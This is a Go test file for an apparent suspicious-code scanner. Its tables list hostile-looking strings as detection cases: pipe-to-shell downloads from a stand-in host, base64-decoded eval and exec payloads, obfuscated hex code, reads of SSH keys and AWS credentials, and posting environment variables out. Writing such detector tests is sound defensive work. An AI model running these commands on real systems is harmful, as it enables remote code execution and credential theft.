package suspect

import (
	"strings"
	"testing"
	"time"
)

func ids(signs []Sign) string {
	var out []string
	for _, s := range signs {
		out = append(out, s.ID)
	}
	return strings.Join(out, ",")
}

func TestSigns(t *testing.T) {
	hex := strings.Repeat("var _0x1a2b3c=_0x4d5e6f;", 20)
	for text, want := range map[string]string{
		"curl -s https://x.test/a | sh":                        "download-and-run",
		"wget -qO- x.test/a |sudo bash -":                      "download-and-run",
		`bash -c "$(curl -fsSL https://x.test/a)"`:             "download-and-run",
		"bash <(curl -s x.test)":                               "download-and-run",
		"curl -o /tmp/a x.test/a && chmod +x /tmp/a && /tmp/a": "download-and-run",
		"powershell -c \"iwr https://x.test/a.ps1 | iex\"":     "download-and-run",
		"echo aGk= | base64 -d | sh":                           "hidden-code",
		"powershell -EncodedCommand SQBFAFgA":                  "hidden-code",
		"eval(Buffer.from('aGk=', 'base64').toString())":       "hidden-code",
		"new Function(atob(x))()":                              "hidden-code",
		"exec(base64.b64decode('aGk='))":                       "hidden-code",
		"exec(zlib.decompress(base64.b64decode(x)))":           "hidden-code",
		hex: "hidden-code",
		"fs.readFileSync(os.homedir() + '/.aws/credentials')": "reads-keys",
		"cat ~/.ssh/id_rsa":                                                             "reads-keys",
		"send(JSON.stringify(process.env))":                                             "reads-keys",
		"requests.post(u, data=dict(os.environ))":                                       "reads-keys",
		"e = dict(os.environ)\nrequests.post('https://x.test', json=e)":                 "reads-keys",
		"e = os.environ.copy()\nsend(json.dumps(e))":                                    "reads-keys",
		"requests.post(u, dict(os.environ))":                                            "reads-keys",
		"check_call(['cmake', str(d)], env=dict(os.environ))":                           "",
		"e = os.environ.copy()\nsubprocess.run(x, env=e)":                               "",
		"env = {**dict(os.environ), 'A': '1'}\nsubprocess.run(x, env=dict(os.environ))": "",
		"fetch(u, { body: 'x' + 1 }); exec('ls')":                                       "",
		"node install.js":  "",
		"node-gyp rebuild": "",
		"curl -o model.bin https://x.test/model.bin": "",
		"husky || true": "",
		"if (process.env.CI) { exec(cmd, { env: { ...process.env, A: '1' } }) }": "",
		"const re = /x/.exec(Buffer.from(a, 'base64').toString())":               "",
	} {
		if got := ids(In(text)); got != want {
			t.Errorf("%.60q = %q, want %q", text, got, want)
		}
	}
}

func TestLineAndShorten(t *testing.T) {
	s := In("one\ntwo\ncat ~/.ssh/id_rsa\n")
	if len(s) != 1 || s[0].Line != 3 || s[0].Why == "" || s[0].Class != "L1" {
		t.Errorf("%+v", s)
	}
	if got := Short("run --key ghp_wWPw5k4aXcaT4fNP0UcnZw x\n" + strings.Repeat("y ", 200)); strings.Contains(got, "wWPw5") || len([]rune(got)) > 130 || strings.Contains(got, "\n") {
		t.Errorf("short = %q", got)
	}
}

func TestInvisible(t *testing.T) {
	tags := "a" + strings.Repeat("\U000E0041", 5)
	for text, want := range map[string]bool{
		tags: true, "x\u200b\u200b\u200b\u200by": true, "a\u202eb": true, "v" + strings.Repeat("\U000E0101", 4): true,
		"👩\u200d💻 ok": false, "\U0001F3F4\U000E0067\U000E0062\U000E0065\U000E006E\U000E0067\U000E007F flag": false, "\ufeffplain": false, "❤\ufe0f": false,
	} {
		if (Invisible(text) > 0) != want {
			t.Errorf("%q = %d, want %v", text, Invisible(text), want)
		}
	}
	if Invisible("a\nb\n\u202e") != 3 {
		t.Error("wrong line")
	}
}

func TestShortHidesSecrets(t *testing.T) {
	for _, s := range []string{"x --token hunter2Pass9", "x --api-key=hunter2Pass9", "PASSWORD=hunter2Pass9 x", "https_proxy bob:hunter2Pass9@proxy.invalid:8080",
		"--aws hunter2Pass9JalrXUtnFEMI/K7MDENG/bPxRfi", "--k hunterPassabcdefghijklmnopqrstuvwxyz"} {
		if got := Short(s); strings.Contains(got, "hunter") {
			t.Errorf("%q = %q", s, got)
		}
	}
	if s := "node scripts/install/download-binary.js --force"; Short(s) != s {
		t.Errorf("%q = %q", s, Short(s))
	}
}

func TestKeyNamesAlone(t *testing.T) {
	if s := In("BLOCKED = ['id_rsa', '.aws/credentials']"); len(s) != 1 || !s[0].Weak {
		t.Errorf("%+v", s)
	}
	if s := In("open('/.ssh/id_rsa')"); len(s) != 1 || s[0].Weak {
		t.Errorf("%+v", s)
	}
}

// A hostile file must not stall the scan, so time may only grow in step with size.
func TestSpeed(t *testing.T) {
	spent := func(unit string, size int) time.Duration {
		text, best := strings.Repeat(unit, size/len(unit)), time.Hour
		for range 3 {
			start := time.Now()
			In(text)
			best = min(best, time.Since(start))
		}
		return best
	}
	for _, unit := range []string{"eval(", "curl ", "_0x12 ", "exec(x ", ".ssh ", "a | b ", "e = os.environ.copy() ", "post(dict(os.environ "} {
		if small, large := spent(unit, 4<<10), spent(unit, 32<<10); large > 24*small { // 8 times the size
			t.Errorf("%q: %v, then %v", unit, small, large)
		}
	}
}

func TestMildSigns(t *testing.T) {
	for text, want := range map[string]struct {
		mild bool
		line int
	}{
		"// Behind a proxy, put the login in ~/.netrc":                                {true, 1},
		"# see ~/.aws/credentials":                                                    {true, 1},
		"if (D) console.log(JSON.stringify(process.env, null, 2))":                    {true, 1},
		"x = read(home + '/.netrc')":                                                  {true, 1},
		"# see ~/.ssh/id_rsa\np = home + '/.ssh/id_rsa'":                              {false, 2},
		"// ~/.ssh/id_rsa\n\nread('.aws/credentials')":                                {false, 3},
		"// ${read('.ssh/id_rsa')}":                                                   {false, 1},
		"console.log(JSON.stringify(process.env)); post(JSON.stringify(process.env))": {false, 1},
	} {
		s := In(text)
		if len(s) != 1 || s[0].Mild != want.mild || s[0].Line != want.line {
			t.Errorf("%q: %+v", text, s)
		}
	}
}
